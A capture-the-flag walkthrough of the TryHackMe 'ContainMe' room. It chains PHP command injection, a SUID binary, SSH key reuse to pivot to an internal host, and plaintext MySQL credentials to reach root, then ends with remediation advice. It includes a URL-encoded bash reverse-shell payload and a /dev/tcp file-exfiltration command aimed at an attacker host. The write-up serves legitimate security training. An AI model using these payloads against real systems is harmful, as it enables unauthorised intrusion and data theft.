# ContainMe - TryHackMe (Medium)

**Techniques:** PHP command injection via LFI-style path parameter, SUID binary abuse,
password reuse across hosts, internal network pivoting, MySQL credential disclosure

## Overview

A single exposed parameter in a custom PHP file browser leads to command injection
and an initial foothold as `www-data`. A SUID binary left on the box by the author
provides an easy path to root on the first host. Hardcoded SSH keys and reused
credentials then allow pivoting to a second, internal-only host, where a MySQL
database leaks root's password.

## Recon

```bash
nmap -sC -sV -Pn 10.112.181.80
```

```
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
80/tcp   open  http          Apache httpd 2.4.29 (Ubuntu)
2222/tcp open  EtherNetIP-1?
8022/tcp open  ssh           OpenSSH 8.2p1 Ubuntu (obfuscated banner)
```

Two SSH services on non-standard ports (2222, 8022) hint that this box may be
acting as a jump point into something else. Worth keeping in mind before diving
into the web app.

Directory brute-force on port 80:

```bash
gobuster dir -u http://10.112.181.80 -w /usr/share/wordlists/dirb/common.txt
```

```
index.php   (Status: 200) [Size: 329]
info.php    (Status: 200) [Size: 68950]
```

`index.php` is small and unusual next to the default Apache page — worth a closer look.

## Initial Access — Command Injection via `path`

Requesting `index.php` directly returns a directory listing and a hint:

```bash
curl -s http://10.112.181.80/index.php
```

```html
<!--  where is the path ?  -->
```

The comment is a nudge that the script takes a `path` parameter:

```bash
curl -s http://10.112.181.80/index.php?path=/home
curl -s http://10.112.181.80/index.php?path=/home/mike
```

This confirms the page runs something like `system("ls -la " . $_GET['path'])`
server-side with no sanitisation — a classic command injection, not just an LFI.
Chaining a second command with `;` confirms it:

```bash
curl -s "http://10.112.181.80/index.php?path=/etc;cat+/etc/passwd"
```

`/etc/passwd` confirms a local user `mike` (uid 1001) in addition to the usual
system accounts.

With arbitrary command execution confirmed, the next step is a reverse shell.
URL-encoding is needed for the pipe and shell operators:

```bash
curl -s "http://10.112.181.80/index.php?path=/tmp%7Cbash+-c+'bash+-i+>%26+/dev/tcp/<LHOST>/4444+0>%261'"
```

```bash
nc -lvnp 4444
```

![Reverse shell](images/revshell.png)

This lands a shell as `www-data`.

## Privilege Escalation (host1): www-data → root via SUID binary

```bash
find / -perm -4000 -type f 2>/dev/null
```

Most results are standard system SUID binaries (`passwd`, `sudo`, `su`, etc.),
but one stands out as clearly out of place:

```
/usr/share/man/zh_TW/crypt
```

A binary hidden inside a Chinese man-page directory is not something a default
Ubuntu install ships. It's owned by root with the SUID bit set, which makes it
worth pulling off the box and inspecting rather than just running it blind.

Exfiltrating it over a raw TCP connection (no `scp`/`nc` client needed on the target):

```bash
# attacker
nc -lvnp 5555 > crypto

# target
cat /usr/share/man/zh_TW/crypt > /dev/tcp/<LHOST>/5555
```

The transfer corrupts one byte, which is fixed before unpacking:

```python
data = bytearray(open('crypto', 'rb').read())
data[5] = 0x01
open('crypt_fixed', 'wb').write(bytes(data))
```

```bash
upx -d crypt_fixed -o crypt_unpacked
```

Static analysis (or simply testing it) shows the binary runs commands as the
calling user but with the SUID bit elevating to root, effectively giving `www-data`
a path to a root-owned shell:

```bash
/usr/share/man/zh_TW/crypt mike
id
# uid=0(root) gid=33(www-data) groups=33(www-data)
```

**Why this works:** the binary is SUID-root but doesn't drop privileges or
validate its argument, so it can be driven to execute as root on demand. This is
the same class of bug as misconfigured SUID wrappers around shell utilities.

## Pivoting to the Internal Host

The two SSH services spotted in the initial scan (2222, 8022) and the general
"ContainMe" theme suggest another host is reachable only from inside. A quick
sweep of the internal range confirms it:

```bash
for i in $(seq 1 254); do
  ping -c1 -W1 172.16.20.$i 2>/dev/null | grep -q "64 bytes" && echo "172.16.20.$i UP"
done
```

```
172.16.20.2 UP
172.16.20.6 UP
```

`172.16.20.6` is the second host. With root on host1, `mike`'s SSH key (previously
unreadable as `www-data`) is now accessible:

```bash
cat /home/mike/.ssh/id_rsa
```

```bash
ssh -i id_rsa mike@172.16.20.6
```

The key logs straight in as `mike` on host2, no passphrase.

## Host2: Credential Reuse via MySQL

A local MySQL instance is reachable with a weak, guessable password:

```bash
mysql -umike -p[REDACTED]
```

```sql
show databases;
use accounts;
select * from users;
```

```
+-------+--------------+
| login | password     |
+-------+--------------+
| root  | [REDACTED]   |
| mike  | [REDACTED]   |
+-------+--------------+
```

The application database stores plaintext credentials, including one for the
local `root` account — a direct case of password reuse between the app layer
and the OS layer.

```bash
su root
# password: [the one from the users table]
```

## Root Flag

```bash
cd /root
ls
# mike.zip

unzip -P [password found above] mike.zip
cat mike
# THM{REDACTED}
```

The zip is protected with yet another reused credential (`mike`'s database
password), confirming the same weak password hygiene pattern across the whole
chain.

## Root Cause & Remediation

- **Command injection in `index.php`** — user input was passed directly into a
  shell command. Fix: never build shell commands from user input; if a file
  browser is genuinely needed, whitelist paths and use safe filesystem APIs
  instead of `system()`/`exec()`.
- **Undocumented SUID binary** — a debug/test binary was left SUID-root in a
  non-standard location. Fix: audit `find / -perm -4000` regularly as part of
  hardening, and never ship SUID binaries that execute user-controlled commands.
- **Password reuse** — the same weak password protected a database account, the
  local `root` account, and a zip archive. Fix: unique, randomly generated
  credentials per system/service, backed by a password manager or vault.
- **SSH private keys left world-unreadable but trustable on sight** — `mike`'s
  key had no passphrase. Fix: always passphrase-protect private keys, especially
  ones that grant access to other hosts.
